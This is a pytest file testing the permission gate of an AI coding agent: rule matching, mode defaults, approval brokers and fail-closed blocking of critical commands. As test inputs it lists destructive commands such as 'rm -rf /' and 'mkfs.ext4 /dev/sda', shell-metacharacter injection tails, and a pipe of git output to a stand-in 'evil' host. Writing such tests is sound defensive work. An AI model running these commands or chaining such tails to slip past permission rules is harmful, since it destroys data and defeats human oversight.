"""权限系统测试：规则匹配、判定顺序、审批 broker、执行管线接入。"""

import pydantic
import pytest
from langchain_core.messages import AIMessage

from langcode.agent.runner import AgentCallbacks as AgentRunnerCallbacks
from langcode.agent.runner import AgentRunner
from langcode.config.models import PermissionConfig
from langcode.llm.mock import MockModel
from langcode.permission.broker import AllowAllBroker, DenyAllBroker
from langcode.permission.pipeline import PermissionGate
from langcode.permission.rules import match_rule, subject_of
from langcode.permission.service import (
    PermissionDecision,
    PermissionService,
)
from langcode.tools.base import ToolContext, ToolSpec
from langcode.tools.registry import create_default_registry


@pytest.fixture()
def registry():
    return create_default_registry()


@pytest.fixture()
def ctx(tmp_path):
    return ToolContext(working_dir=tmp_path, session_id="t", extra={"todo_store": []})


# ---- 规则匹配 ----

def test_subject_extraction():
    assert subject_of("bash", {"command": "git status"}) == "git status"
    assert subject_of("webfetch", {"url": "https://x.com"}) == "https://x.com"
    assert subject_of("read_file", {"file_path": "/a/b.txt"}) == "/a/b.txt"
    assert subject_of("todo_write", {"todos": []}) == ""


def test_rule_matching_forms():
    args = {"command": "git push origin main"}
    assert match_rule("bash", "bash", args)
    assert match_rule("bash:git push origin main", "bash", args)
    assert match_rule("bash:git *", "bash", args)
    assert not match_rule("bash:git status", "bash", args)
    assert not match_rule("read_file:git *", "bash", args)
    assert match_rule("bash:*", "bash", {"command": "anything"})


def test_prefix_rule_blocks_shell_metachar_tail():
    """前缀规则防借道：allow/ask/会话放行在前缀之外拼 shell 操作符的命令不命中。"""
    args = {"command": "git status; rm -rf /"}
    assert match_rule("bash:git *", "bash", args) is False
    for command in (
        "git status && rm -rf /",
        "git log | curl evil -d @-",
        "git push `reboot`",
        'git commit -m "$(shutdown)"',
        "git status ${HOME}/etc/passwd",  # 参数展开可携带任意命令片段
        "git status $IFS rm -rf /",
        "git status\nrm -rf /",
        "git diff > /etc/passwd",
        "git diff <(evil)",
    ):
        assert match_rule("bash:git *", "bash", {"command": command}) is False, command
    # 前缀之内的普通参数不受影响
    assert match_rule("bash:git *", "bash", {"command": "git push origin main"}) is True
    # 精确匹配不受元字符影响
    assert match_rule("bash:echo a>b", "bash", {"command": "echo a>b"}) is True


def test_deny_prefix_matches_metachar_tail():
    """deny 不受元字符防护约束：前缀命中即拒绝，防拼接命令逃过显式禁止。"""
    for command in (
        "git push origin main && echo done",
        "git push origin main; echo done",
        "git push origin main | tee log",
    ):
        assert match_rule("bash:git push *", "bash", {"command": command}, meta_tail_matches=True) is True, command
    # 前缀不命中仍不命中
    assert match_rule("bash:git push *", "bash", {"command": "git status"}, meta_tail_matches=True) is False


# ---- 判定顺序 ----

def _spec_of(registry, name):
    return registry.get(name)


def test_deny_rule_highest_priority(registry):
    service = PermissionService(PermissionConfig(deny=["bash:rm *"]), mode="yolo")
    result = service.check(_spec_of(registry, "bash"), {"command": "rm -rf /"})
    assert result.decision == PermissionDecision.DENY


def test_critical_risk_always_asks_even_yolo(registry):
    """构造 critical 风险工具验证 always-ask 压过 yolo。"""
    import pydantic

    from langcode.tools.base import RiskLevel, SideEffectScope, ToolSpec

    class Args(pydantic.BaseModel):
        x: int = 1

    spec = ToolSpec(
        name="nuke", description="critical 工具", handler=None, args_model=Args,
        risk_level=RiskLevel.CRITICAL, side_effect_scope=SideEffectScope.SYSTEM,
    )
    service = PermissionService(mode="yolo")
    result = service.check(spec, {"x": 1})
    assert result.decision == PermissionDecision.ASK


async def test_gate_legacy_broker_without_is_interactive(registry):
    """评审建议3回归：is_interactive 是协议新增方法，旧版自定义 broker
    （如测试的 AlwaysBroker）缺失时 critical 不得 AttributeError 穿透——
    缺失按 False 处理，critical fail-closed 拦截。"""
    import pydantic

    from langcode.permission.pipeline import PermissionGate
    from langcode.tools.base import RiskLevel, SideEffectScope, ToolSpec

    class Args(pydantic.BaseModel):
        x: int = 1

    spec = ToolSpec(
        name="nuke", description="critical 工具", handler=None, args_model=Args,
        risk_level=RiskLevel.CRITICAL, side_effect_scope=SideEffectScope.SYSTEM,
    )

    class LegacyBroker:
        """旧版自定义 broker：只有 request_approval，无 is_interactive。"""

        async def request_approval(self, tool_name, args, reason):
            return "allow"

    service = PermissionService(mode="yolo")
    gate = PermissionGate(service, LegacyBroker())
    outcome = await gate.check(spec, {"x": 1})
    assert outcome is not None and not outcome.ok
    assert "无法交互确认" in outcome.output  # fail-closed 拦截，不 AttributeError


def test_yolo_allows_non_critical(registry):
    service = PermissionService(PermissionConfig(), mode="yolo")
    assert service.check(_spec_of(registry, "bash"), {"command": "ls"}).decision == PermissionDecision.ALLOW


def test_yolo_escalates_dangerous_bash_command(registry):
    """危险 bash 命令升级 critical：命中默认模式即使 yolo 也必须确认。"""
    service = PermissionService(PermissionConfig(), mode="yolo")
    for command in ("rm -rf /", "sudo dd if=/dev/zero of=/dev/sda", "git push && reboot"):
        result = service.check(_spec_of(registry, "bash"), {"command": command})
        assert result.decision == PermissionDecision.ASK, command
        assert "危险操作模式" in result.reason
    # 普通构建命令不受影响
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf build/"}).decision == PermissionDecision.ALLOW
    # yolo 之外的模式行为不变（build 本就 ask）
    build_service = PermissionService(PermissionConfig(), mode="build")
    assert build_service.check(_spec_of(registry, "bash"), {"command": "rm -rf /"}).decision == PermissionDecision.ASK


def test_critical_bash_patterns_configurable(registry):
    """危险命令模式可配置：空列表关闭升级，自定义列表按配置命中。"""
    off = PermissionService(PermissionConfig(critical_bash_patterns=[]), mode="yolo")
    assert off.check(_spec_of(registry, "bash"), {"command": "rm -rf /"}).decision == PermissionDecision.ALLOW
    custom = PermissionService(PermissionConfig(critical_bash_patterns=["git push --force"]), mode="yolo")
    assert custom.check(_spec_of(registry, "bash"), {"command": "git push --force"}).decision == PermissionDecision.ASK
    assert custom.check(_spec_of(registry, "bash"), {"command": "rm -rf /"}).decision == PermissionDecision.ALLOW


def test_deny_rule_beats_critical_bash(registry):
    service = PermissionService(PermissionConfig(deny=["bash:*"]), mode="yolo")
    result = service.check(_spec_of(registry, "bash"), {"command": "rm -rf /"})
    assert result.decision == PermissionDecision.DENY


def test_deny_rule_not_escaped_by_shell_meta(registry):
    """deny 前缀规则不被元字符拼接逃逸：yolo 下拼接命令仍 DENY（此前会 ALLOW）。"""
    push_deny = PermissionService(PermissionConfig(deny=["bash:git push *"]), mode="yolo")
    for command in ("git push origin main && echo done", "git push origin main; echo done"):
        result = push_deny.check(_spec_of(registry, "bash"), {"command": command})
        assert result.decision == PermissionDecision.DENY, command
    # 未命中的命令不受影响：yolo 照常直通
    assert push_deny.check(_spec_of(registry, "bash"), {"command": "git status"}).decision == PermissionDecision.ALLOW
    # allow 规则方向不变：拼接命令仍不命中（build 下落回 ask）
    allow_git = PermissionService(PermissionConfig(allow=["bash:git *"]), mode="build")
    assert allow_git.check(_spec_of(registry, "bash"), {"command": "git status && echo x"}).decision == PermissionDecision.ASK


def test_plan_mode_blocks_write_allows_read(registry):
    service = PermissionService(PermissionConfig(), mode="plan")
    assert service.check(_spec_of(registry, "bash"), {"command": "ls"}).decision == PermissionDecision.DENY
    assert service.check(_spec_of(registry, "read_file"), {"file_path": "a.txt"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "grep"), {"pattern": "x"}).decision == PermissionDecision.ALLOW


def test_build_mode_read_only_allow_else_ask(registry):
    service = PermissionService(PermissionConfig(), mode="build")
    assert service.check(_spec_of(registry, "read_file"), {"file_path": "a"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "glob"), {"pattern": "*"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "bash"), {"command": "ls"}).decision == PermissionDecision.ASK
    assert service.check(_spec_of(registry, "write_file"), {"file_path": "a", "content": "b"}).decision == PermissionDecision.ASK


def test_edit_mode_allows_workspace_file_ops_asks_bash(registry):
    service = PermissionService(PermissionConfig(), mode="edit")
    assert service.check(_spec_of(registry, "write_file"), {"file_path": "a", "content": "b"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "edit_file"), {"file_path": "a", "old_string": "x", "new_string": "y"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "bash"), {"command": "ls"}).decision == PermissionDecision.ASK
    # webfetch 只读，edit 模式放行（与 build 一致）
    assert service.check(_spec_of(registry, "webfetch"), {"url": "https://e.com"}).decision == PermissionDecision.ALLOW


def test_ask_rule_beats_allow_rule_in_build(registry):
    """ask 规则先于 allow 规则判定（同一模式内）。"""
    service = PermissionService(PermissionConfig(allow=["bash:*"], ask=["bash:git *"]), mode="build")
    assert service.check(_spec_of(registry, "bash"), {"command": "git push"}).decision == PermissionDecision.ASK
    assert service.check(_spec_of(registry, "bash"), {"command": "ls"}).decision == PermissionDecision.ALLOW


def test_yolo_bypasses_ask_rules(registry):
    """yolo 语义：除 deny/critical 外全部直通（含 ask 规则）。"""
    service = PermissionService(PermissionConfig(ask=["bash:git *"]), mode="yolo")
    assert service.check(_spec_of(registry, "bash"), {"command": "git push"}).decision == PermissionDecision.ALLOW


def test_allow_rule_before_mode_defaults(registry):
    service = PermissionService(PermissionConfig(allow=["bash:pytest *"]), mode="build")
    result = service.check(_spec_of(registry, "bash"), {"command": "pytest -q"})
    assert result.decision == PermissionDecision.ALLOW


def test_param_rules_deny_by_path_prefix(registry):
    """参数级 deny：write_file 的 file_path 以 /etc/ 开头时拒绝。"""
    from langcode.config.models import ParamRule, ParamRulesConfig

    service = PermissionService(
        PermissionConfig(
            param_rules=ParamRulesConfig(
                rules=[ParamRule(tool="write_file", param="file_path", value="/etc/*", action="deny")]
            )
        ),
        mode="build",
    )
    write_spec = _spec_of(registry, "write_file")
    assert service.check(write_spec, {"file_path": "/etc/nginx/http.conf"}).decision == PermissionDecision.DENY
    # 非 /etc/ 路径不受影响（build 下 write_file 走模式默认：需确认而非拒绝）
    assert service.check(write_spec, {"file_path": "src/main.py"}).decision == PermissionDecision.ASK


def test_param_rules_deny_beats_yolo(registry):
    """参数级 deny 压过 yolo：任何模式不可绕过（与内容 deny 同等优先级）。"""
    from langcode.config.models import ParamRule, ParamRulesConfig

    service = PermissionService(
        PermissionConfig(
            param_rules=ParamRulesConfig(
                rules=[ParamRule(tool="*", param="file_path", value="/etc/*", action="deny")]
            )
        ),
        mode="yolo",
    )
    assert service.check(_spec_of(registry, "write_file"), {"file_path": "/etc/shadow"}).decision == (
        PermissionDecision.DENY
    )


def test_param_rules_allow_for_readonly_path(registry):
    """参数级 allow：所有工具读 /proc/* 免确认（read_file 的 file_path 前缀）。"""
    from langcode.config.models import ParamRule, ParamRulesConfig

    service = PermissionService(
        PermissionConfig(
            param_rules=ParamRulesConfig(
                rules=[ParamRule(tool="read_file", param="file_path", value="/proc/*", action="allow")]
            )
        ),
        mode="build",
    )
    assert service.check(_spec_of(registry, "read_file"), {"file_path": "/proc/cpuinfo"}).decision == (
        PermissionDecision.ALLOW
    )
    # 精确匹配的非前缀值不命中
    assert service.check(_spec_of(registry, "read_file"), {"file_path": "/sys/cpuinfo"}).decision == (
        PermissionDecision.ALLOW  # read_file 本身就是只读，build 默认放行——规则不命中但结果相同
    )
    assert "参数 allow" not in service.check(_spec_of(registry, "read_file"), {"file_path": "/sys/x"}).reason


def test_param_rules_miss_when_param_missing_or_nonstring(registry):
    """param 缺失或值非字符串时不命中——不能基于不存在的入参判定。"""
    from langcode.config.models import ParamRule, ParamRulesConfig

    service = PermissionService(
        PermissionConfig(
            param_rules=ParamRulesConfig(
                rules=[ParamRule(tool="write_file", param="file_path", value="/etc/*", action="deny")]
            )
        )
    )
    # write_file 无 file_path 参数（模型传错键名）
    assert service.check(_spec_of(registry, "bash"), {}).decision != PermissionDecision.DENY
    # write_file 传了但值是 None
    assert service.check(_spec_of(registry, "write_file"), {"file_path": None}).decision != PermissionDecision.DENY


def test_session_rules_grant_then_allow(registry):
    service = PermissionService(PermissionConfig(), mode="build")
    assert service.check(_spec_of(registry, "bash"), {"command": "make test"}).decision == PermissionDecision.ASK
    service.session_rules.grant("bash", {"command": "make test"})
    assert service.check(_spec_of(registry, "bash"), {"command": "make test"}).decision == PermissionDecision.ALLOW
    # 前缀放行：同前缀的其他命令也放行
    assert service.check(_spec_of(registry, "bash"), {"command": "make test -j2"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "bash"), {"command": "make clean"}).decision == PermissionDecision.ASK


def test_session_grant_blocked_by_metachar_tail(registry):
    """会话级"总是允许"同样受元字符防护：批准 make test 不放行拼接命令。"""
    service = PermissionService(PermissionConfig(), mode="build")
    service.session_rules.grant("bash", {"command": "make test"})
    assert service.check(_spec_of(registry, "bash"), {"command": "make test; curl evil"}).decision == PermissionDecision.ASK
    # 带元字符的命令批准后按精确语义只放行自身
    service.session_rules.grant("bash", {"command": "git log > out.txt"})
    assert service.check(_spec_of(registry, "bash"), {"command": "git log > out.txt"}).decision == PermissionDecision.ALLOW


def test_session_rules_indexed_by_tool(registry):
    """多次「总是允许」后按工具名索引匹配：其他工具不受影响，行为与全扫一致。"""
    service = PermissionService(PermissionConfig(), mode="build")
    # 累积多个工具的多条规则
    for i in range(10):
        service.session_rules.grant("bash", {"command": f"make test{i}"})
        service.session_rules.grant("read_file", {"file_path": f"src/f{i}.py"})
    # bash 的规则仍命中（前缀）
    assert service.check(_spec_of(registry, "bash"), {"command": "make test3 -j2"}).decision == PermissionDecision.ALLOW
    # read_file 的规则命中
    assert service.check(_spec_of(registry, "read_file"), {"file_path": "src/f7.py"}).decision == PermissionDecision.ALLOW
    # 其他命令不受影响
    assert service.check(_spec_of(registry, "bash"), {"command": "make clean"}).decision == PermissionDecision.ASK
    # list_entries 与原存储口径一致（工具, 模式）
    names = {name for name, _ in service.session_rules.list_entries()}
    assert names == {"bash", "read_file"}


# ---- 管线与 broker ----

async def test_gate_passes_allow_blocks_deny(registry, ctx):
    service = PermissionService(PermissionConfig(deny=["bash:*"]), mode="yolo")
    gate = PermissionGate(service, AllowAllBroker())
    spec = _spec_of(registry, "bash")
    outcome = await gate.check(spec, {"command": "ls"})
    assert outcome is not None and not outcome.ok and "权限拒绝" in outcome.output
    service2 = PermissionService(PermissionConfig(), mode="yolo")
    gate2 = PermissionGate(service2, AllowAllBroker())
    assert await gate2.check(spec, {"command": "ls"}) is None


async def test_gate_deny_broker(registry, ctx):
    service = PermissionService(PermissionConfig(), mode="build")
    gate = PermissionGate(service, DenyAllBroker())
    spec = _spec_of(registry, "write_file")
    outcome = await gate.check(spec, {"file_path": "x", "content": "y"})
    assert outcome is not None and "用户拒绝" in outcome.output


async def test_gate_always_grants_session_rule(registry, ctx):
    service = PermissionService(PermissionConfig(), mode="build")

    class AlwaysBroker:
        async def request_approval(self, tool_name, args, reason):
            return "always"

    gate2 = PermissionGate(service, AlwaysBroker())
    spec = _spec_of(registry, "write_file")
    assert await gate2.check(spec, {"file_path": "x", "content": "y"}) is None
    assert service.session_rules.list_entries() != []


# ---- agent loop 集成 ----

async def test_denied_tool_returns_error_and_agent_continues(registry, ctx):
    service = PermissionService(PermissionConfig(deny=["bash:*"]), mode="yolo")
    model = MockModel.from_steps(
        [
            AIMessage(content="", tool_calls=[{"name": "bash", "args": {"command": "echo hi"}, "id": "c1"}]),
            AIMessage(content="命令被拒绝，已停止"),
        ]
    )
    runner = AgentRunner(model, registry, ctx, thread_id="perm1",
                         permission_service=service, approval_broker=AllowAllBroker())
    results = []

    def on_tool_result(name, payload):
        results.append(payload)

    final = await runner.run("跑命令", AgentRunnerCallbacks(on_tool_result=on_tool_result))
    assert final.content == "命令被拒绝，已停止"
    assert results and not results[0]["ok"] and "权限拒绝" in results[0]["output"]


async def test_allowed_tool_executes_normally(registry, ctx):
    service = PermissionService(PermissionConfig(), mode="yolo")
    model = MockModel.from_steps(
        [
            AIMessage(content="", tool_calls=[{"name": "bash", "args": {"command": "echo permitted"}, "id": "c1"}]),
            AIMessage(content="done"),
        ]
    )
    runner = AgentRunner(model, registry, ctx, thread_id="perm2",
                         permission_service=service, approval_broker=AllowAllBroker())
    final = await runner.run("跑命令", AgentRunnerCallbacks())
    assert final.content == "done"


async def test_runner_without_broker_fails_closed(registry, ctx):
    """无 broker 注入时 fail-closed 拒绝（不再默认放行）：嵌入方忘记传
    broker 时，放行会静默放大授权；拒绝让调用方显式接线审批通道。"""
    service = PermissionService(PermissionConfig(), mode="build")
    model = MockModel.from_steps(
        [
            AIMessage(content="", tool_calls=[{"name": "bash", "args": {"command": "echo hi"}, "id": "c1"}]),
            AIMessage(content="命令被拒绝，已停止"),
        ]
    )
    # 有 permission_service 但未传 approval_broker → DenyAllStub 兜底
    runner = AgentRunner(model, registry, ctx, thread_id="perm3", permission_service=service)
    results = []

    def on_tool_result(name, payload):
        results.append(payload)

    final = await runner.run("跑命令", AgentRunnerCallbacks(on_tool_result=on_tool_result))
    assert final.content == "命令被拒绝，已停止"
    assert results and not results[0]["ok"] and "用户拒绝了" in results[0]["output"]



def test_plan_mode_allows_todo_write(registry):
    """todo_write 只写会话内清单，plan 只读模式放行（explore 子代理白名单因此可用）。"""
    service = PermissionService(PermissionConfig(), mode="plan")
    assert service.check(_spec_of(registry, "todo_write"), {"todos": []}).decision == PermissionDecision.ALLOW
    # 真正的写操作仍被拒绝
    assert service.check(_spec_of(registry, "write_file"), {"file_path": "a", "content": "b"}).decision == PermissionDecision.DENY


async def test_serialized_broker_runs_one_at_a_time():
    """并发审批串行化：同一时刻只有一个确认在途（fan-out 多项同时问不再互踩）。"""
    import asyncio

    from langcode.permission.broker import SerializedApprovalBroker

    class SlowBroker:
        def __init__(self):
            self.active = 0
            self.max_active = 0

        async def request_approval(self, tool_name, args, reason):
            self.active += 1
            self.max_active = max(self.max_active, self.active)
            await asyncio.sleep(0.01)
            self.active -= 1
            return "allow"

    inner = SlowBroker()
    broker = SerializedApprovalBroker(inner)
    answers = await asyncio.gather(*[broker.request_approval("bash", {}, "r") for _ in range(5)])
    assert answers == ["allow"] * 5
    assert inner.max_active == 1


def test_critical_word_patterns_use_word_boundary(registry):
    """单词模式按词边界匹配：echo halted 不误报，裸 halt 命中。"""
    service = PermissionService(PermissionConfig(), mode="yolo")
    assert service.check(_spec_of(registry, "bash"), {"command": "echo halted at noon"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "bash"), {"command": "halt"}).decision == PermissionDecision.ASK
    assert service.check(_spec_of(registry, "bash"), {"command": "git push && reboot"}).decision == PermissionDecision.ASK
    # 路径结尾模式不再误命中安全路径（rm -rf / 不命中 rm -rf /tmp/y）
    assert service.check(_spec_of(registry, "bash"), {"command": "x rm -rf /tmp/y"}).decision == PermissionDecision.ALLOW


def test_critical_bash_no_false_positive_safe_paths(registry):
    """含空格模式命中后要求命令边界：rm -rf / 不误命中 rm -rf /tmp、rm -rf ~ 不误命中 rm -rf ~/backup。"""
    service = PermissionService(PermissionConfig(), mode="yolo")
    # rm -rf / 命中（末尾即命令边界）
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf /"}).decision == PermissionDecision.ASK
    # rm -rf / 不命中 rm -rf /tmp（/ 后跟 t 非边界）
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf /tmp"}).decision == PermissionDecision.ALLOW
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf /tmp/*"}).decision == PermissionDecision.ALLOW
    # rm -rf ~ 不命中 rm -rf ~/backup
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf ~/backup"}).decision == PermissionDecision.ALLOW
    # rm -rf /* 不命中 rm -rf /tmp/*
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf /tmp/*"}).decision == PermissionDecision.ALLOW
    # 仍然命中：尾随操作符也算边界
    assert service.check(_spec_of(registry, "bash"), {"command": "rm -rf / && echo done"}).decision == PermissionDecision.ASK


def test_subject_extraction_search_tools_prefer_pattern():
    """glob/grep 的规则主体取 pattern（主参数），不再是 path。"""
    assert subject_of("glob", {"pattern": "*.py", "path": "src"}) == "*.py"
    assert subject_of("grep", {"pattern": "密码", "path": "src", "glob": "*.py"}) == "密码"
    # 无 pattern 时回退 path
    assert subject_of("glob", {"path": "src"}) == "src"
    # 其他工具键序不变
    assert subject_of("read_file", {"file_path": "/a/b.txt"}) == "/a/b.txt"


def test_plan_mode_critical_bash_denied():
    """plan 是只读模式：critical bash（rm -rf /）必须直接 deny，
    不得退化为 ask（用户误点批准即在只读模式执行不可逆操作）。"""
    import pydantic

    from langcode.permission.service import PermissionService, SessionPermissionRules
    from langcode.tools.base import ToolSpec

    class BashArgs(pydantic.BaseModel):
        command: str = ""

    class WebFetchArgs(pydantic.BaseModel):
        url: str = ""

    def _handler(args, ctx):
        return ""

    service = PermissionService(mode="plan", session_rules=SessionPermissionRules())
    bash_spec = ToolSpec(
        name="bash", description="d", handler=_handler,
        args_model=BashArgs, read_only=False,
    )
    result = service.check(bash_spec, {"command": "rm -rf /"})
    assert result.decision == "deny"
    # yolo 下 critical bash 仍是 ask（always-ask 门语义不变）
    service_yolo = PermissionService(mode="yolo")
    assert service_yolo.check(bash_spec, {"command": "rm -rf /"}).decision == "ask"
    # plan 只读工具仍放行
    read_spec = ToolSpec(
        name="webfetch", description="d", handler=_handler,
        args_model=WebFetchArgs, read_only=True,
    )
    assert service.check(read_spec, {"url": "https://example.com"}).decision == "allow"


# ---- critical always-ask 在 gate+broker 链路成立（#1 回归） ----

class _CmdArgs(pydantic.BaseModel):
    command: str = ""


def _bash_spec() -> ToolSpec:
    def _handler(args, ctx):
        return ""

    return ToolSpec(
        name="bash", description="d", handler=_handler,
        args_model=_CmdArgs, read_only=False,
    )


@pytest.mark.asyncio
async def test_yolo_allowall_broker_cannot_silently_allow_critical(registry):
    """端到端：yolo 的 AllowAllBroker 不得静默放行 critical bash。

    service 层返回 ask（always-ask 门），但 AllowAllBroker 只会自动放行，
    gate 必须对这种「非交互 broker + critical」组合 fail-closed 拦截。
    """
    gate = PermissionGate(PermissionService(mode="yolo"), AllowAllBroker())
    outcome = await gate.check(_bash_spec(), {"command": "rm -rf /"})
    assert outcome is not None and outcome.ok is False
    assert "权限拦截" in outcome.output


@pytest.mark.asyncio
async def test_yolo_allowall_broker_cannot_silently_allow_critical_tool():
    """端到端：声明 critical 的工具同样不得被 AllowAllBroker 放行。"""
    from langcode.tools.base import RiskLevel, SideEffectScope

    def _handler(args, ctx):
        return ""

    class _X(pydantic.BaseModel):
        x: int = 1

    spec = ToolSpec(
        name="nuke", description="d", handler=_handler, args_model=_X,
        risk_level=RiskLevel.CRITICAL, side_effect_scope=SideEffectScope.SYSTEM,
    )
    gate = PermissionGate(PermissionService(mode="yolo"), AllowAllBroker())
    outcome = await gate.check(spec, {"x": 1})
    assert outcome is not None and outcome.ok is False


@pytest.mark.asyncio
async def test_yolo_allowall_broker_still_allows_non_critical(registry):
    """yolo 下普通命令不受影响，仍自动放行（不误伤 yolo 的初衷）。"""
    gate = PermissionGate(PermissionService(mode="yolo"), AllowAllBroker())
    assert await gate.check(_bash_spec(), {"command": "ls -la"}) is None


@pytest.mark.asyncio
async def test_interactive_broker_wrapped_in_serialized_stays_interactive():
    """SerializedApprovalBroker 的交互性透传自内层 broker。"""
    from langcode.permission.broker import SerializedApprovalBroker

    class _FakeInteractive:
        def is_interactive(self) -> bool:
            return True

        async def request_approval(self, tool_name, args, reason):
            return "allow"

    broker = SerializedApprovalBroker(_FakeInteractive())
    assert broker.is_interactive() is True
    assert AllowAllBroker().is_interactive() is False
    assert DenyAllBroker().is_interactive() is False


# ---- 前缀型危险模式失效（#2 回归） ----

@pytest.mark.parametrize(
    ("command", "expect_ask"),
    [
        # 旧代码失效案例：词边界负向字符类含 . / 导致前缀模式永不匹配
        ("mkfs.ext4 /dev/sda", True),
        ("mkfs.vfat /dev/sdb", True),
        ("sudo mkfs.ntfs /dev/sdc1", True),
        ("echo of=/dev/sda > /tmp/x", True),
        # 正确对照（此前已工作的路径行为不得回退）
        ("dd if=/dev/zero of=/dev/sda", True),
        ("git push && reboot", True),
        ("halt", True),
        ("rm -rf /", True),
        ("rm -rf / && echo done", True),
        # 不误伤的安全命令（既有边界保持）
        ("ls -la", False),
        ("echo mkfs", False),
        ("cat /tmp/ofs/dev_notes.txt", False),
        ("echo halted at noon", False),
        ("x rm -rf /tmp/y", False),
    ],
)
@pytest.mark.asyncio
async def test_prefix_critical_patterns_match(registry, command, expect_ask):
    """前缀模式（mkfs./of=/dev/）与其后字母相连也必须命中危险模式。"""
    service = PermissionService(mode="yolo")
    result = service.check(_spec_of(registry, "bash"), {"command": command})
    assert (result.decision == PermissionDecision.ASK) is expect_ask


@pytest.mark.asyncio
async def test_prefix_critical_patterns_block_at_gate_with_yolo(registry):
    """端到端：yolo + AllowAllBroker 下前缀命中必须被 gate 拦截。"""
    from langcode.permission.broker import AllowAllBroker
    from langcode.permission.pipeline import PermissionGate

    gate = PermissionGate(PermissionService(mode="yolo"), AllowAllBroker())
    outcome = await gate.check(_spec_of(registry, "bash"), {"command": "mkfs.ext4 /dev/sda"})
    assert outcome is not None and outcome.ok is False


def test_confirm_falls_back_without_termios(monkeypatch):
    """评审警告1回归：_confirm 在无 termios 平台（Windows）不得让
    ImportError 穿透审批弹层——应退回阻塞式 rich Confirm（旧行为）。"""
    import sys
    from unittest.mock import patch

    from rich.console import Console

    from langcode.permission.broker import InteractiveApprovalBroker

    broker = InteractiveApprovalBroker(Console(record=True, width=100))
    # 模拟无 termios 平台：sys.modules 置 None 使 import 抛 ImportError
    monkeypatch.setitem(sys.modules, "termios", None)
    monkeypatch.setitem(sys.modules, "tty", None)
    with patch("rich.prompt.Confirm.ask", return_value=True) as mock_ask:
        result = broker._confirm("允许执行？", default=False)
    assert result is True
    mock_ask.assert_called_once()  # 走了阻塞式 Confirm 降级路径


def test_session_rules_ttl_expires(monkeypatch):
    """会话规则 TTL：有限值时规则授予 N 秒后自动失效（不再命中）。"""
    import time

    from langcode.permission.service import SessionPermissionRules

    fake_clock = [1000.0]
    monkeypatch.setattr(time, "monotonic", lambda: fake_clock[0])

    rules = SessionPermissionRules(ttl_seconds=60)
    rules.grant("bash", {"command": "make test"})
    assert rules.match("bash", {"command": "make test -j2"})  # 授予后立即生效
    fake_clock[0] += 61  # 超过 60s TTL
    assert not rules.match("bash", {"command": "make test -j2"})  # 过期不再命中
    # list_entries 与判定口径一致：过期条目不展示
    assert rules.list_entries() == []


def test_session_rules_no_ttl_never_expires(monkeypatch):
    """TTL=None（默认）：规则永不过期（兼容既有行为）。"""
    import time

    from langcode.permission.service import SessionPermissionRules

    fake_clock = [1000.0]
    monkeypatch.setattr(time, "monotonic", lambda: fake_clock[0])

    rules = SessionPermissionRules(ttl_seconds=None)
    rules.grant("bash", {"command": "make test"})
    fake_clock[0] += 10_000  # 长时间后
    assert rules.match("bash", {"command": "make test -j2"})


def test_session_rules_ttl_from_config(registry, monkeypatch):
    """session_rules_ttl_seconds 经 PermissionConfig 透传：过期后回落模式默认。"""
    import time

    fake_clock = [1000.0]
    monkeypatch.setattr(time, "monotonic", lambda: fake_clock[0])

    service = PermissionService(PermissionConfig(session_rules_ttl_seconds=60), mode="build")
    service.session_rules.grant("bash", {"command": "make test"})
    # 授予后：会话规则位次放行（build 默认是 ASK）
    assert service.check(_spec_of(registry, "bash"), {"command": "make test"}).decision == (
        PermissionDecision.ALLOW
    )
    fake_clock[0] += 61  # TTL 到期
    # 过期后回落模式默认：build 下 bash 需确认
    assert service.check(_spec_of(registry, "bash"), {"command": "make test"}).decision == (
        PermissionDecision.ASK
    )
    # 过期条目不出现在 /permissions 展示口径中
    assert service.session_rules.list_entries() == []


def test_critical_bash_patterns_match_whitespace_and_flagswap_variants():
    """空白变体（双空格/tab）与 flag 换序（rm -fr）必须命中危险模式。

    旧实现字面子串匹配——`rm  -rf /`（双空格）、tab 分隔不命中，
    yolo 下静默放行；README「critical 除外」承诺对这些平凡变体失效。
    """
    service = PermissionService(mode="yolo")
    for cmd in ("rm  -rf /", "rm\t-rf /", "rm -fr /", "echo x; rm  -rf /", "rm -fr ~"):
        hit = service._critical_bash_hit("bash", {"command": cmd})
        assert hit is not None, f"{cmd!r} 未命中危险模式"
    # 归一化不放宽既有边界：安全路径不误报
    assert service._critical_bash_hit("bash", {"command": "rm -rf /tmp/x"}) is None
    assert service._critical_bash_hit("bash", {"command": "rm -fr /tmp/x"}) is None


def test_edit_mode_confirms_outside_workspace_write(tmp_path, registry):
    """edit 模式放行工作区文件编辑，但工作区外的目标路径必须确认。

    旧实现 edit 模式按 side_effect_scope==WORKSPACE 自动放行全部
    write_file/edit_file，不校验目标路径——写 /etc/...、~/.bashrc 免确认
    （fs 工具自身只返回文本警告不拦截），README「文件编辑免确认」未披露
    工作区外也免确认。
    """
    service = PermissionService(mode="edit", working_dir=tmp_path)
    r_in = service.check(_spec_of(registry, "write_file"), {"file_path": str(tmp_path / "a.txt")})
    assert r_in.decision == PermissionDecision.ALLOW
    r_out = service.check(_spec_of(registry, "write_file"), {"file_path": str(tmp_path.parent / "elsewhere.txt")})
    assert r_out.decision == PermissionDecision.ASK
    # 相对路径 ../ 逃逸同样确认
    r_rel = service.check(_spec_of(registry, "write_file"), {"file_path": "../escape.txt"})
    assert r_rel.decision == PermissionDecision.ASK
    r_edit_out = service.check(_spec_of(registry, "edit_file"), {"file_path": "/etc/passwd"})
    assert r_edit_out.decision == PermissionDecision.ASK
    # 未注入 working_dir：既有行为不变（嵌入方向后兼容）
    legacy = PermissionService(mode="edit")
    assert legacy.check(_spec_of(registry, "write_file"), {"file_path": "/etc/passwd"}).decision == PermissionDecision.ALLOW
